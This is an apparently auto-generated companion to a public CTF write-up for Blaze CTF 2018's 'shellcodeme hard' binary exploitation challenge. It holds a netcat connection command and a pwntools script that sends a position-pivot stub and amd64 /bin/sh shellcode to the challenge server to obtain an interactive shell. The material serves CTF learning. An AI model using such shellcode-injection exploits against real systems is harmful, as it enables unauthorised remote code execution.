# shellcodeme hard (pwn-420)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4A11EF1DF963B262`
> Repository: ByteBandits/writeups
> Original path: blaze-ctf-2018/pwn/shellcodeme_hard/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/blaze-ctf-2018/pwn/shellcodeme_hard/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Blaze CTF 2018
**Difficulty:** 

## Description

Public blaze ctf 2018 write-up for shellcodeme hard (pwn-420).

## Concept

Reproduce the documented solution for shellcodeme hard (pwn-420) and recover the flag.

## Objective

Reproduce the documented solution for shellcodeme hard (pwn-420) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2

## Tools

netcat, python, pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nc shellcodeme.420blaze.in 4200

Author : aweinstock
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
from pwn import *

context(arch='amd64', os='linux', log_level='info')

payload = asm(("push 0x40000000; "*0x100)+("push rbx; "*36)+"push 0x400000; pop rbx; "+("inc ebx; "*0x86d)+"push rbx; ret;")
payload2 = asm(shellcraft.amd64.linux.sh())

s = remote("shellcodeme.420blaze.in", 4200)

s.sendline(payload)
s.sendline(payload2)

s.interactive()
s.close()
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `blaze-ctf-2018/pwn/shellcodeme_hard/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/blaze-ctf-2018/pwn/shellcodeme_hard/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
